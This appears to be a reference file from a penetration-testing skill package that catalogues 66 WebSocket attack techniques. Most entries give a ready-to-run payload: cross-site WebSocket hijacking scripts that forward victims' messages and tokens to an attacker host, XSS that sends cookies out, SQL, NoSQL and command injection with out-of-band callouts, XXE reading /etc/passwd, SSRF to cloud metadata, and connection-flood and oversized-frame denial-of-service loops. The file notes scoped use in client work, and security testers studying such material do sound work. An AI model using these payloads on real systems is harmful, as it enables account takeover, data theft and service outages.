# WebSocket Technique Catalog (65+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload/PoC and when to use it. Grouped §A–§G. Foundation is PortSwigger (WebSockets
testing + CSWSH), OWASP WebSocket Cheat Sheet, and PayloadsAllTheThings; advanced entries
draw on real CVEs/advisories and bounty writeups. Replace destructive actions and real
exfil with scoped, read-only PoCs on your own accounts/infra in client work.

> **Count check:** §A 9 · §B 11 · §C 15 · §D 9 · §E 9 · §F 6 · §G 7 = **66** distinct
> techniques. Pick by what authenticates the handshake (`01` §5), whether `Origin` is
> checked (`05`), and what each message reaches (`04`).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §A — Cross-Site WebSocket Hijacking (handshake CSRF)

Cookie-auth handshake + weak/no origin check + no CSRF token (`02`). All PoCs hosted on
`‹YOUR-HOST›`, victim logged into target in the same browser.

**▸ A1. Read-only hijack (data exfil) ★.** Open the socket, forward every pushed frame.
```js
ws=new WebSocket('wss://‹target›/chat');
ws.onopen=()=>ws.send('READY');
ws.onmessage=e=>fetch('//‹YOUR-HOST›/log?d='+encodeURIComponent(e.data),{mode:'no-cors'});
```

**▸ A2. Write hijack (action as victim) ★.** Send a state-changing message on open.
```js
ws=new WebSocket('wss://‹target›/chat');
ws.onopen=()=>ws.send(JSON.stringify({action:'transfer',to:'‹attacker›',amount:1000}));
```

**▸ A3. Full two-way hijack.** Send a request, read the reply, chain into a second action.
```js
ws.onopen=()=>ws.send(JSON.stringify({action:'getAccount'}));
ws.onmessage=e=>{out(e.data); let t=JSON.parse(e.data).csrf; if(t) ws.send(JSON.stringify({action:'setEmail',email:'a@evil.test',csrf:t}));};
```

**▸ A4. Secret-harvest hijack ★.** Exfiltrate tokens/keys/JWTs the server pushes over WS.
```js
ws.onmessage=e=>new Image().src='//‹YOUR-HOST›/x?m='+encodeURIComponent(e.data); // grep for csrf/jwt/apiKey
```

**▸ A5. Subprotocol-gated hijack.** Server only accepts a named subprotocol → pass it 2nd.
```js
ws=new WebSocket('wss://‹target›/chat',['json']);   // sets Sec-WebSocket-Protocol: json
```

**▸ A6. Null-origin hijack via sandboxed iframe.** `Origin: null` defeats dev/loose checks.
```html
<iframe sandbox="allow-scripts" src="//‹YOUR-HOST›/cswsh.html"></iframe>
```

**▸ A7. Socket.IO / Engine.IO hijack.** Polling handshake is cookie-auth; `withCredentials`.
```js
s=io('wss://‹target›',{withCredentials:true});
s.on('connect',()=>s.emit('getMessages'));
s.onAny((ev,d)=>fetch('//‹YOUR-HOST›/l?e='+ev+'&d='+encodeURIComponent(JSON.stringify(d)),{mode:'no-cors'}));
```

**▸ A8. No-interaction autofire.** Everything fires in `onopen`/top-level — no victim click
needed; just a page view. Combine with an `<img>`/email/ad that loads your HTML.

**▸ A9. CSWSH → HTTP-side ATO chain ★.** Lift a pushed CSRF token over the socket, then use
it on the normal HTTP endpoint (from the same page, `credentials:'include'`) to change the
email/password — turns a read into full takeover (`06`).

---

## §B — Origin-validation bypasses (open the handshake)

For when the server *does* check `Origin` but checks it wrong. Probe with Burp's handshake
wizard (`08`); confirm with a browser PoC where a real browser can produce the origin.

**▸ B1. No origin check at all ★.** Server reads nothing; any `Origin` connects. (Go/Gorilla
`CheckOrigin` returning `true`; `ws` with no `upgrade` handler check — e.g. Nginx-UI < 2.3.5,
Mailpit < 1.28.2.) Confirm by removing/forging `Origin` in the replayed handshake.

**▸ B2. Null origin ★.** Server allowlists/permits `null`. A **sandboxed iframe** (no
`allow-same-origin`), a `data:`/`blob:` document, or a cross-redirect produces `Origin: null`.
```html
<iframe sandbox="allow-scripts" src="//‹YOUR-HOST›/cswsh.html"></iframe>
```

**▸ B3. Reflected origin.** Server echoes whatever `Origin` it receives into its "allowed"
decision (treats request origin as trusted). Any origin connects; set it to yours.

**▸ B4. Substring / `contains` match ★.** Check is `origin.includes("target.com")`. Register
a host that contains it.
```
Origin: https://target.com.attacker.net     Origin: https://attacker-target.com
```

**▸ B5. Suffix / `endsWith` match.** Check is `origin.endsWith("target.com")`.
```
Origin: https://eviltarget.com     Origin: https://nottarget.com
```

**▸ B6. Prefix / `startsWith` match.** Check is `origin.startsWith("https://target.com")`.
```
Origin: https://target.com.attacker.net     Origin: https://target.com@attacker.net
```

**▸ B7. Unanchored / unescaped regex ★.** `/target\.com/` (no `^…$`) or `/target.com/`
(`.` = any char) matches your host.
```
Origin: https://target-com.attacker.net   (matches /target.com/)  ·  https://x.target.com.evil.net
```

**▸ B8. Trusted-subdomain XSS → same-origin socket.** An XSS/HTML-injection on any origin the
WS server trusts (its own subdomain, a sandbox CDN) runs your WS PoC *from a trusted origin*
— the origin check passes legitimately. Chain an XSS on `*.target.com`.

**▸ B9. Scheme / port confusion.** Allowlist entry omits scheme or port: `http://target.com`
accepted alongside `https`, or `:443` vs `:8443` not distinguished → downgrade or alternate-
listener angle.

**▸ B10. Dev-mode / allowlist bypass.** Framework dev origin handling is laxer than prod.
*Next.js CVE-2026-27977*: internal WS endpoints treated `Origin: null` as a bypass even with
`allowedDevOrigins` set (fixed 16.1.7). Test staging/dev builds and `localhost`-style origins.

**▸ B11. Trusted-proxy / forwarded-origin spoof.** Server trusts `X-Forwarded-*` / proxy
headers to derive the origin or client identity. *OpenClaw CVE-2026-32302*: origin check
bypassed in trusted-proxy mode. Forge the header the proxy would set.
```
X-Forwarded-For: 127.0.0.1     X-Forwarded-Host: target.com     Origin: (spoofed/omitted)
```

---

## §C — Message injection (client→server & server→client sinks)

Every field in every frame is untrusted input (`04`). Tamper with Burp WS Repeater or a
non-browser client (`08`). WS is a frequent WAF blind spot — re-test anything HTTP blocked.

**▸ C1. Reflected XSS: message → DOM sink ★.** Server echoes a message the client renders via
`innerHTML`/`document.write`/jQuery `.html()`. `innerHTML` won't run `<script>` — use a
handler.
```json
{"message":"<img src=1 onerror=alert(document.domain)>"}
```

**▸ C2. Stored / broadcast XSS ★.** A chat/notification message is relayed to **other users**
and rendered → fires in *their* origin (high impact, cross-user). Plant then view as a 2nd user.
```json
{"message":"<img src=x onerror=\"fetch('//‹YOUR-HOST›/c?'+document.cookie)\">"}
```

**▸ C3. Blind/self XSS into an internal console.** Message lands in an admin/support/log
viewer that renders HTML → blind-XSS beacon (`06`).
```json
{"message":"<script src=//‹YOUR-HOST›/x?loc=ws-support></script>"}
```

**▸ C4. SQL injection in a message field ★.** A value is concatenated into a server query.
```json
{"user":"' OR '1'='1"}            {"id":"1 UNION SELECT username,password FROM users-- -"}
```

**▸ C5. Blind / time-based SQLi over WS.** No reflection; measure reply latency per frame.
```json
{"user":"admin' AND SLEEP(5)-- -"}        {"id":"1'||pg_sleep(5)--"}
```

**▸ C6. OOB SQLi over WS.** Silent injection → force a DNS/HTTP callout to your collaborator.
```json
{"user":"'; EXEC master..xp_dirtree '\\\\‹ID›.oast.site\\x'-- -"}
```

**▸ C7. NoSQL operator injection (JSON message) ★.** JSON frames map cleanly to Mongo-style
operators — auth bypass / blind extraction without quotes.
```json
{"user":{"$ne":null},"pass":{"$ne":null}}      {"user":"admin","pass":{"$regex":"^a"}}
{"$where":"sleep(5000)||true"}
```

**▸ C8. Command injection in a message field.** A value reaches a shell (ping, converter, git).
```json
{"host":"127.0.0.1; id"}     {"host":"127.0.0.1 | id"}     {"file":"x$(id)"}     {"host":"a`id`"}
```

**▸ C9. Blind/OOB command injection over WS.**
```json
{"host":"127.0.0.1; curl http://‹ID›.oast.site/`whoami`"}
{"host":"127.0.0.1 & nslookup `whoami`.‹ID›.oast.site"}
```

**▸ C10. XXE via an XML message ★.** App message grammar is XML/SOAP and the server parses it
with external entities enabled.
```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><msg>&x;</msg>
<!-- OOB: <!ENTITY % e SYSTEM "http://‹ID›.oast.site/x"> %e; -->
```

**▸ C11. SSTI in a message field.** A message value is rendered server-side through a template
engine (notifications, email preview, chat macros).
```json
{"name":"{{7*7}}"}   {"name":"${7*7}"}   {"name":"#{7*7}"}   {"name":"{{self.__init__.__globals__}}"}
```

**▸ C12. SSRF via a URL field in a message.** Message carries a URL the server fetches
(avatar, webhook, preview, import).
```json
{"avatarUrl":"http://169.254.169.254/latest/meta-data/"}   {"url":"http://‹ID›.oast.site/"}
```

**▸ C13. Path traversal / LFI via a message filename.** Message names a file the server reads.
```json
{"file":"../../../../etc/passwd"}      {"file":"..%2f..%2f..%2fetc%2fpasswd"}
```

**▸ C14. Insecure deserialization in a message ★.** Binary (opcode 0x2) or encoded text frame
is deserialized (Java, .NET, PHP, Python pickle, Node, protobuf, MessagePack). Send a gadget-
chain blob; probe type confusion on the binary channel (`04`).
```
(binary frame) rO0ABQ...        // java.io.Serializable gadget (ysoserial) — probe, don't detonate on prod
```

**▸ C15. IDOR via a message object id + business-logic tampering ★.** Swap an id/room/tenant
in the message, or tamper amounts/roles/flags the server trusts from the client.
```json
{"action":"getMessages","conversationId":"‹OTHER-USER-ID›"}
{"action":"purchase","itemId":42,"price":0}     {"action":"setRole","user":"me","role":"admin"}
```

---

## §D — Authentication & authorization flaws

The structural WS bugs: auth pinned at the handshake, authz not re-checked per message (`05`).

**▸ D1. Handshake-only auth, no per-message authz ★.** Authenticate as a low-priv user, then
send a privileged action message. Enforced only at handshake = privilege escalation.
```json
{"action":"deleteUser","id":7}     {"action":"adminBroadcast","msg":"x"}     // sent as a normal user
```

**▸ D2. Pre-auth message acceptance.** Socket opens unauthenticated (auth is a later message);
server acts on messages sent *before* the auth message arrives.
```json
(immediately on open, no auth message first)  {"action":"getSecrets"}
```

**▸ D3. Channel / room / topic authorization bypass ★.** Subscribe/join an arbitrary channel
you shouldn't access (pub/sub, STOMP destination, graphql subscription topic).
```json
{"type":"subscribe","channel":"admin:events"}     SUBSCRIBE\ndestination:/topic/other-tenant\n
```

**▸ D4. Token-in-URL leakage.** `wss://host/ws?token=‹jwt›` leaks via access logs, `Referer`
(of sub-resources the page loads), proxy logs, and browser history. Harvest from any of those
→ replay the token to open an authenticated socket (`05`).

**▸ D5. JWT weaknesses in the first message / handshake.** The WS auth token is a JWT with
`alg:none`, weak secret, or no signature check. Forge/elevate claims (cross-ref `jwt` skill).
```json
{"auth":"‹forged-jwt alg=none, role=admin›"}
```

**▸ D6. Session fixation on the socket.** Server binds the socket to a session id you can set
pre-auth (or doesn't rotate it on privilege change); fix a known session then ride it.

**▸ D7. No session revocation / expiry on live sockets ★.** The socket outlives logout,
password change, or token expiry — it keeps acting with cached privileges. Log out on one tab,
confirm the socket still works.

**▸ D8. Privilege caching across downgrade.** Role captured at handshake; after the account is
demoted/suspended mid-session, the open socket retains the old role until reconnect.

**▸ D9. Handshake header trust for security decisions.** Server bases authn/authz on a
spoofable handshake header (`X-Forwarded-For` = internal IP ⇒ admin; custom header ⇒ trusted).
Set it from a non-browser client (`05`).

---

## §E — Transport, handshake & protocol abuse

**▸ E1. `ws://` cleartext downgrade / MITM ★.** App uses (or can be forced to) plain `ws://`:
sniff/modify tokens and messages on a shared network path. Flag any `ws://` in production.

**▸ E2. Mixed-content / forced-`ws` gap.** An HTTPS page that opens `ws://` is mixed-content
blocked — a site relying on `ws://` either serves over HTTP or has a broken/insecure fallback.

**▸ E3. Subprotocol (`Sec-WebSocket-Protocol`) abuse.** Negotiate a more-permissive or legacy
subprotocol, or smuggle a bearer token / unexpected value through the header the server trusts.
```
Sec-WebSocket-Protocol: admin, v12.stomp      Sec-WebSocket-Protocol: ‹token-as-subprotocol›
```

**▸ E4. Version / extension downgrade.** Request a legacy draft (`Sec-WebSocket-Version: 8`/
Hixie) or force `permessage-deflate` the server mishandles — weaker parsing/behavior.

**▸ E5. HTTP request smuggling via the Upgrade.** Desync on a proxy that mishandles
`Upgrade: websocket` + `Content-Length`/`Transfer-Encoding`, or HTTP/2→WS CONNECT (RFC 8441)
tunneling quirks. Smuggle a second request behind the handshake (cross-ref `request-smuggling`).

**▸ E6. H2C / upgrade smuggling to reach WS-internal routes.** Abuse `Connection`/`Upgrade`
header handling to tunnel to a backend WS endpoint not meant to be exposed.

**▸ E7. `permessage-deflate` compression oracle.** With compression on and a secret reflected
in frames, a CRIME/BREACH-style length side-channel can leak the secret char-by-char.

**▸ E8. Tunneled-service abuse ★.** WS tunnels to VNC/SSH/FTP/DB (e.g. websockify, guacamole):
an XSS or CSWSH reaching that socket drives the backend service from the victim's browser.

**▸ E9. 101 handshake caching / response confusion.** A cacheable or malformed `101`/pre-
upgrade response poisons intermediaries or confuses the client — rare, but check CDN/proxy
behavior around the upgrade.

---

## §F — Denial of service & resource exhaustion

Run only with explicit permission and off production (`06`). Prefer a single safe
demonstration over sustained load.

**▸ F1. Connection flood.** Open many sockets to exhaust the server's connection pool /
per-process fd limit (no per-user/per-IP cap).
```
for i in $(seq 1 10000); do websocat wss://‹target›/ws & done   # DEMO ONLY, scoped
```

**▸ F2. Large-frame / oversized payload.** No `maxPayload` → one huge frame exhausts memory.
```
head -c 100000000 /dev/zero | tr '\0' 'A' | websocat wss://‹target›/ws
```

**▸ F3. Message flood (no rate limit).** Blast thousands of messages/sec on one socket; watch
CPU/broadcast fan-out.

**▸ F4. Slow-loris / idle hold.** Open sockets and send nothing (or only pings); no idle
timeout ⇒ connections pile up.

**▸ F5. Decompression bomb.** With `permessage-deflate`, send a tiny frame that inflates to
gigabytes server-side.

**▸ F6. Broadcast amplification.** One cheap message triggers a large fan-out to all subscribers
(e.g. a crafted presence/typing event) — asymmetric cost.

---

## §G — Tooling, delivery & advanced

**▸ G1. Burp WS Repeater tamper ★.** Send a frame to Repeater, edit each field, resend on the
live socket; use the handshake wizard (clone/reconnect) to change cookies/origin/token (`08`).

**▸ G2. `websocat` manual client.** Scriptable, no SOP, forge any header — reach server-side
injection the browser can't (not CSWSH; keep impacts separate).
```
websocat -H='Cookie: session=‹s›' -H='Origin: https://evil' wss://‹target›/ws
```

**▸ G3. `wsrepl` REPL + plugins.** Interactive REPL; plugins hook `init`/`on_message_sent`/
`on_message_received` to auto-auth, wrap payloads, and parse replies for fuzzing (`08`).

**▸ G4. `ws-harness` + sqlmap/ffuf.** Turn a WS endpoint into a local HTTP proxy with a
`[FUZZ]` template so HTTP tools fuzz frames.
```
python ws-harness.py -u "ws://‹target›/authenticate-user" -m ./message.txt
sqlmap -u http://127.0.0.1:8000/?fuzz=test --tables --tamper=base64encode --dump
```

**▸ G5. `websocket-turbo-intruder`.** PortSwigger extension: custom Python to fuzz frames at
speed (race conditions, char-walk blind extraction, brute auth messages).

**▸ G6. Message replay (no nonce/timestamp) ★.** Capture a signed/privileged message and
resend it later or N times — no replay protection ⇒ duplicate transfers, re-trigger actions.

**▸ G7. `socketsleuth` (Burp extension).** WS-focused tooling: auto-tamper rules, message diff,
intruder-style field fuzzing inside Burp.

---

## Choosing fast

- Cookie-auth handshake, no CSRF token? → **§A** (CSWSH); if origin is checked → **§B** first.
- Server validates `Origin` but maybe wrongly? → **§B** (missing/null/reflected/substring/
  suffix/regex/dev/proxy).
- A message field reaches a sink? → **§C** (pick the injection by context) and `04`.
- Low-priv user, privileged actions, other users' ids? → **§D** (per-message authz) and `05`.
- `ws://`, proxies, subprotocols, tunnels? → **§E** and `05`.
- Availability in scope? → **§F** (scoped, off-prod).
- Need to actually fire/fuzz it? → **§G** and `08-methodology-and-tools.md`.
